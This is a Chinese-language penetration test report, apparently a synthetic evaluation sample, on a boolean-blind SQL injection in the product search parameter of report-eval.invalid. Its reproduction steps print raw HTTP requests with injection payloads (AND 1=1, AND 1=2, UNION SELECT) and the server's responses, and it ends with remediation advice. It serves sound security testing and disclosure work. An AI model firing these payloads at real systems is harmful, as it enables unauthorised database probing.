# report-eval.invalid 渗透测试报告（2026-12-08）

报告编号 eval-injection，生成于 2026-12-08 10:00

## 概况

测试对象：report-eval.invalid。本次确认问题 1 项：高危 1。

漏洞清单：

1. f_injection（高危）商品查询参数布尔盲注

测试对象：report-eval.invalid（https://report-eval.invalid），安全评价：存在风险。

### f_injection 商品查询参数布尔盲注

**等级与定级依据**：高危——布尔盲注成立：真假条件响应稳定分化且各重复两次；UNION 被拦截，未注入出数据。一句话终局危害：已登录用户可通过查询参数控制商品查询的结果集。

**类型与 CWE**：SQL 注入（布尔盲注）（CWE-89）

**影响资产**：report-eval.invalid

**漏洞URL**：
https://report-eval.invalid/api/products

**描述**：正常关键词 alpha 返回 1 条测试商品；在关键词后追加真假 SQL 条件，真条件都返回 1 条、假条件都返回 0 条，各重复两次结果稳定。查询参数进入服务端 SQL 判定；UNION 请求返回 400，未取得查询结果。

**测试账号与会话上下文**：测试账号 user-a 为项目自建的普通用户。

**复现步骤**

**步骤 1：基线：正常关键词 alpha 返回 1 条**

已登录普通用户

```http
GET /api/products?name=alpha HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 55

{"items":[{"id":"product-a","name":"alpha"}],"total":1}
```

证据：[E01-request.txt](evidence/E01-request.txt)、[E01-response.txt](evidence/E01-response.txt)

**步骤 2：真条件：追加 AND 1=1 仍返回 1 条**

URL 编码后随关键词提交

```http
GET /api/products?name=alpha%27%20AND%201%3D1--%20 HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 55

{"items":[{"id":"product-a","name":"alpha"}],"total":1}
```

证据：[E02-request.txt](evidence/E02-request.txt)、[E02-response.txt](evidence/E02-response.txt)

**步骤 3：假条件：追加 AND 1=2 返回 0 条**

```http
GET /api/products?name=alpha%27%20AND%201%3D2--%20 HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 22

{"items":[],"total":0}
```

证据：[E03-request.txt](evidence/E03-request.txt)、[E03-response.txt](evidence/E03-response.txt)

**步骤 4：真条件重复验证：仍返回 1 条**

同一请求重复发送，排除偶发

```http
GET /api/products?name=alpha%27%20AND%201%3D1--%20 HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 55

{"items":[{"id":"product-a","name":"alpha"}],"total":1}
```

证据：[E04-request.txt](evidence/E04-request.txt)、[E04-response.txt](evidence/E04-response.txt)

**步骤 5：假条件重复验证：仍返回 0 条**

```http
GET /api/products?name=alpha%27%20AND%201%3D2--%20 HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 22

{"items":[],"total":0}
```

证据：[E05-request.txt](evidence/E05-request.txt)、[E05-response.txt](evidence/E05-response.txt)

**步骤 6：UNION 尝试：返回 400，未取得查询结果**

```http
GET /api/products?name=alpha%27%20UNION%20SELECT%20NULL--%20 HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json
Content-Length: 26

{"error":"query_rejected"}
```

证据：[E06-request.txt](evidence/E06-request.txt)、[E06-response.txt](evidence/E06-response.txt)

**危害**：
1. 真假 SQL 条件使结果集在 1 条与 0 条之间稳定分化（各重复两次），查询参数进入服务端 SQL 判定
2. UNION 请求被 400 拦截，未取得数据导出

**修复建议**：
1. 商品查询参数改为参数化查询
2. 对查询入口补 SQL 注入回归用例

**核验记录**：pass。只测试恒真和恒假常量，没有使用依赖数据库字段值的条件，也未读取数据库字段或其他用户数据；没有验证写入、命令执行或跨系统影响。

## 附录：复验说明

测试账号 user-a 为项目自建的普通用户。
